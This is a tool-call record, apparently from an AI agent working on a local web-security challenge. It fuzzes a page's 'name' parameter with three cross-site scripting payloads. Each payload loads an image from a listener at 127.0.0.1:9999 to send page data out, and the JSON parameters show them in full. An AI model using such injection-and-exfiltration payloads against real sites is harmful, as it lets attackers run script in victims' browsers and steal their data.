# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"solution-text","max-requests":3,"url":"http://127.0.0.1:32810/page?name={{urlescape({{params(payload)}})}}","variables":{"payload":["new Image().src='http://127.0.0.1:9999/a?d='+encodeURIComponent(alert.toString())","new Image().src='http://127.0.0.1:9999/b?d='+encodeURIComponent(Object.getOwnPropertyDescriptor(window,String.fromCharCode(97,108,101,114,116)))","new Image().src='http://127.0.0.1:9999/c?d='+encodeURIComponent(window.onerror)"]}},"identifier":"xss_introspect_exfil"}
```

